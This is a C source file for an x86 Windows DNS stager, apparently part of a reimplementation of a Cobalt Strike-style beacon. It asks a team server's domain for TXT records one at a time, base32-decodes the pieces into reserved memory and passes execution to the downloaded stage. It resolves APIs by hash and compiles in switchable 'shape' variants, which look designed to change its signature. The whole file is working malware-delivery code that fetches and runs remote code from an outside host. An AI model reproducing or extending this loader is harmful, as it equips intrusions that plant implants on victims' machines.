/* stagers/dns.c - what an x86 windows/beacon_dns/reverse_dns_txt listener
 * stages with. (x86 only: the DNS_RECORD read below is the 32-bit one - the
 * same data lies 8 bytes further on in a 64-bit process - and the official
 * DNS stager was x86 only as well, ScListener.hasStager there.)
 *
 * One TXT question at a time, through the system's own resolver
 * (dnsapi!DnsQuery_A), as the official stager asked:
 *
 *     <counter>.stage.<id>.<domain>          or, with dns_stager_subhost,
 *     <counter><subhost>.<domain>
 *
 * The counter is three characters and goes aaa, baa, caa ... zaa, aba ... :
 * the first character is the low digit (CommonUtils.toTripleOffset on the
 * team server), which makes 17576 questions. The suffix behind the counter
 * is the extra record, exactly as the team server wrote it - with its
 * leading dot in the first form and none in the second, because that is
 * where the team server looks for the "stage" label and for the subhost
 * (beacon/BeaconDNS.respond_nosync).
 *
 * The team server hands the stage out in pieces of 255 characters
 * (BeaconDNS.serveStage), and a piece that comes back shorter is the last
 * one - as the official stager took it: 255 means another question is due.
 * What the pieces spell:
 *
 *     <the profile's dns_stager_prepend><base32 of [key][length ^ key][words]>
 *
 * The skip record says how many characters the preamble is. Base32 is five
 * bits a character (RFC 4648, A-Z then 2-7), where the official stager had
 * NetBIOS at four: 159 bytes of stage to a question instead of 127. The
 * bits not yet eight wait for the next character, across the pieces.
 *
 * A question that comes back with nothing (no record, a name nobody knows)
 * is asked again - the same name, the counter does not move - a second
 * later, up to STG_DNS_TRIES times; the official one waited five seconds
 * and had 95 tries. An empty piece ends the stage once some of it came
 * (what the team server answers past the end of it); with none of it, it
 * counts as a question that came back with nothing.
 *
 * What comes out of the base32 is the stage in the form every stager of
 * ours takes it (stager.h, STG_M_DECODE), decoded by stg_go.
 *
 * What the thread ends with (stager.h has the numbers): STG_E_MODULE and
 * STG_E_API for dnsapi.dll (and kernel32's Sleep), STG_E_IO + 1 questions
 * that came back with nothing until the tries ran out, STG_E_STAGE for a
 * character that is not of the alphabet or a stage longer than the buffer,
 * and what stg_go returns for a stage that does not hold up. */

#if !defined(_M_IX86)
#error "stagers/dns.c is an x86 stager: the DNS_RECORD it reads is the 32-bit one"
#endif

struct stg_dnsrec;

typedef unsigned long (__stdcall *STG_DNSQUERY_A)(const char *, unsigned short, unsigned long, void *,
                                                  struct stg_dnsrec **, void *);
typedef void          (__stdcall *STG_DNSFREE)(struct stg_dnsrec *, unsigned long);
typedef void          (__stdcall *STG_SLEEP)(unsigned long);

/* DNS_RECORD as far as a TXT record goes (32-bit), measured on 19044
 * (_re/zigprobe/dns_probe.py, 2026-12-08): DnsQuery_A hands back this list
 * under the flags below as under DNS_QUERY_STANDARD, the string count at
 * +0x18 and the first string's pointer behind it; a record with ONE empty string has
 * count 1 and a pointer that is not null; no answer and NXDOMAIN come back
 * as 9501 and 9003, with nothing to free */
struct stg_dnsrec {
    struct stg_dnsrec * next;       /* +0x00 pNext */
    char              * name;       /* +0x04 pName */
    unsigned short      type;       /* +0x08 wType */
    unsigned short      length;     /* +0x0A wDataLength */
    unsigned long       flags;      /* +0x0C dwFlags */
    unsigned long       ttl;        /* +0x10 dwTtl */
    unsigned long       reserved;   /* +0x14 dwReserved */
    unsigned long       count;      /* +0x18 the TXT data: dwStringCount */
    char *              strings[1]; /* +0x1C pStringArray: an array IN the record - the first string's pointer is what lies at +0x1C (a first version had a pointer to the array here, read the string's first four bytes - "CAD" - for its address, and faulted: stg_dbg.py, 2026-12-08) */
};

#define STG_DNS_TXT           16                  /* DNS_TYPE_TEXT */
/* the official stager's set. BYPASS_CACHE is the one that matters: without
 * it the resolver answers a question asked a second time out of its cache,
 * the stage would stop at a piece that once came back with nothing (the
 * dns_probe: with flags 0 the second "no answer" never reached the wire) */
#define STG_DNS_FLAGS         0x248UL
#define STG_DNS_FREE          1                   /* DnsFreeRecordList */
#define STG_DNS_TRIES         100                 /* questions in a row that came back with nothing (the count starts again at every piece) */
#define STG_DNS_PIECE         255                 /* characters in a full piece */
#define STG_DNS_COUNTER       'a'                 /* the digits run a..z */

/* one character of base32, its value in c, into the stage buffer. Five
 * bits a character; what is not yet eight waits in *bits / *held for the
 * next one, across the pieces - 255 is not a multiple of eight */
STG_INLINE void stg_b32(struct stg * s, unsigned long * bits, unsigned long * held, unsigned char c) {
    *bits = (*bits << 5) | c;
    *held += 5;
    if (*held >= 8) {
        *held -= 8;
        s->base[s->fill++] = (unsigned char)(*bits >> *held);
    }
}

/* one range of the alphabet: *c inside it (first .. first + count) gets the
 * value, which goes back into *c */
#define STG_B32_RANGE(c, first, count, value) \
    if ((unsigned long)*(c) - (first) <= (count)) { \
        *(c) = (unsigned char)((unsigned long)*(c) - (first) + (value)); \
        return 1; \
    }

/* A-Z is 0..25 and 2-7 is 26..31 (RFC 4648). Returns 1 and leaves the
 * value in *c (a lower-case letter as its upper-case one); 2 for the
 * padding ('=' behind the last full group, which gives no value); 0 for
 * anything else, which is not the stage. Which range is tried first is
 * STG_S_TEXT (a shape: hashes.py) - the same three either way. */
STG_INLINE int stg_b32_value(unsigned char * c) {
#if STG_S_TEXT == 0
    STG_B32_RANGE(c, 'A', 25, 0)
    STG_B32_RANGE(c, '2', 5, 26)
    STG_B32_RANGE(c, 'a', 25, 0)
#elif STG_S_TEXT == 1
    STG_B32_RANGE(c, 'A', 25, 0)
    STG_B32_RANGE(c, 'a', 25, 0)
    STG_B32_RANGE(c, '2', 5, 26)
#else
    STG_B32_RANGE(c, '2', 5, 26)
    STG_B32_RANGE(c, 'a', 25, 0)
    STG_B32_RANGE(c, 'A', 25, 0)
#endif
    return *c == '=' ? 2 : 0;
}

unsigned long stg_run(struct stg * s) {
    STG_DNSQUERY_A DnsQuery_A;
    STG_DNSFREE    DnsFree;
    STG_SLEEP      Sleep;
    struct stg_dnsrec * rec, * r;
    STG_PTR dns;
    const char * text, * suffix;
    char name[3 + STG_L_STR + 1], mod[8];
    unsigned long bits = 0, held = 0, drop, fails, i, c, n, last, bad, over, code;

    ((unsigned long *)mod)[0] = STG_W4('d', 'n', 's', 'a');   /* dnsapi */
    ((unsigned long *)mod)[1] = STG_W4('p', 'i', 0, 0);
    dns = (STG_PTR)s->LoadLibraryA(mod);
    if (dns == 0)
        return STG_E_MODULE;
#if STG_S_ORDER == 0
    DnsQuery_A = (STG_DNSQUERY_A)stg_export(dns, STG_H_DnsQuery_A);
    DnsFree    = (STG_DNSFREE)stg_export(dns, STG_H_DnsFree);
#else
    DnsFree    = (STG_DNSFREE)stg_export(dns, STG_H_DnsFree);
    DnsQuery_A = (STG_DNSQUERY_A)stg_export(dns, STG_H_DnsQuery_A);
#endif
    Sleep = (STG_SLEEP)stg_export(s->kern, STG_H_Sleep);
    if (DnsQuery_A == NULL || DnsFree == NULL || Sleep == NULL)
        return STG_E_API;

    /* the question: three characters of counter, then the suffix as it lies
     * (it ends in a NUL inside its buffer, stg_config). The stage buffer is
     * reserved whole before or behind that (a shape) and committed as the
     * stage is decoded into it (stg_commit): nothing is in it until the
     * first piece comes. */
    name[0] = name[1] = name[2] = STG_DNS_COUNTER;
#if STG_S_RESERVE == 0
    s->base = s->VirtualAlloc(0, STG_RESERVE, STG_MEM_RESERVE, STG_PAGE_NOACCESS);
#endif
    suffix = s->text + STG_O_EXTRA;
#if STG_S_SCAN == 0
    for (n = 0; n < STG_L_STR && suffix[n] != 0; n++)
        name[3 + n] = suffix[n];
    name[3 + n] = 0;
#else
    for (n = 0; n < STG_L_STR && suffix[n] != 0; n++)
        ;
    __movsb(name + 3, suffix, n);
    name[3 + n] = 0;
#endif
    drop = s->stg_skip;                 /* the preamble, in characters */
#if STG_S_RESERVE != 0
    s->base = s->VirtualAlloc(0, STG_RESERVE, STG_MEM_RESERVE, STG_PAGE_NOACCESS);
#endif
    if (s->base == NULL)
        return stg_fail(s, STG_E_ALLOC);

    /* fails counts the questions in a row that came back with nothing and
     * starts again at every piece (a first version counted the loop's turns
     * instead, and the hundredth piece ended the stager: STG_E_IO + 1 in
     * the self-test's 600 KB case). `over` says the loop was left for the
     * hand-over to the stage; without it, and with code where it is, the
     * tries ran out. rec is freed where it is read and put to zero at once
     * (the free at the end of the loop is for a record still held; a first
     * version freed it twice on an empty piece, and the heap complained). */
    code = STG_E_IO + 1;
    fails = over = 0;
    for (;;) {
        rec = 0;
        if (DnsQuery_A(name, STG_DNS_TXT, STG_DNS_FLAGS, 0, &rec, 0) != 0) {
            if (++fails >= STG_DNS_TRIES)
                break;
            Sleep(1000);                /* nothing came back: ask again */
            continue;
        }
        /* the TXT record among those that came - the name may be behind a
         * CNAME - and its first string */
        for (r = rec; r != 0 && r->type != STG_DNS_TXT; r = r->next)
            ;
        text = (r != 0 && r->count != 0) ? r->strings[0] : 0;
        if (text == 0 || *text == 0) {
            /* an empty piece: the stage is over, once some of it came */
            DnsFree(rec, STG_DNS_FREE);
            rec = 0;
            if (s->fill != 0) {
                over = 1;
                break;
            }
            if (++fails >= STG_DNS_TRIES)
                break;
            Sleep(1000);
            continue;
        }
        fails = 0;
        if (!stg_commit(s)) {
            code = STG_E_ALLOC;
            break;
        }
#if STG_S_DROP == 0
        last = bad = 0;
        for (i = 0; i < STG_DNS_PIECE; i++) {
            c = (unsigned char)text[i];
            if (c == 0) {               /* shorter than a piece: the last one */
                last = 1;
                break;
            }
            if (drop != 0) {            /* the profile's preamble */
                drop--;
                continue;
            }
#else
        /* the profile's preamble comes off the piece first. What is left of
         * the piece ends a piece's worth behind its first character, which
         * is where the test for the last one looks; a piece that was all
         * preamble (or a last one that is) leaves nothing to decode */
        n = 0;
        while (drop != 0 && text[n] != 0) {
            drop--;
            n++;
        }
        last = bad = 0;
        for (i = n; i < STG_DNS_PIECE; i++) {
            c = (unsigned char)text[i];
            if (c == 0) {               /* shorter than a piece: the last one */
                last = 1;
                break;
            }
#endif
            n = stg_b32_value((unsigned char *)&c);
            if (n == 2)
                continue;
            if (n == 0) {
                bad = 1;
                break;
            }
            stg_b32(s, &bits, &held, (unsigned char)c);
        }
        DnsFree(rec, STG_DNS_FREE);
        rec = 0;
        if (bad) {
            code = STG_E_STAGE;
            break;
        }
        /* a piece is 159 bytes at most: the room for the next one */
        if (s->fill + STG_DNS_PIECE + STG_CHUNK > STG_RESERVE) {
            code = STG_E_STAGE;
            break;
        }
        if (last) {
            over = 1;
            break;
        }
        /* the next piece: the first character is the low digit */
#if STG_S_LOOP == 0
        if (++name[0] > 'z') {
            name[0] = STG_DNS_COUNTER;
            if (++name[1] > 'z') {
                name[1] = STG_DNS_COUNTER;
                name[2]++;
            }
        }
#else
        for (i = 0; i < 3; i++) {
            if (++name[i] <= 'z')
                break;
            name[i] = STG_DNS_COUNTER;
        }
#endif
    }
    if (rec != 0)
        DnsFree(rec, STG_DNS_FREE);
    if (over) {
        if (s->fill == 0) {
            /* nothing came out of it: a stage that was all preamble */
            code = STG_E_SHORT;
        } else {
            code = stg_go(s, s->base);
            /* when stg_go comes back it has given the buffer up itself */
            s->base = NULL;
        }
    }
    return stg_fail(s, code);
}
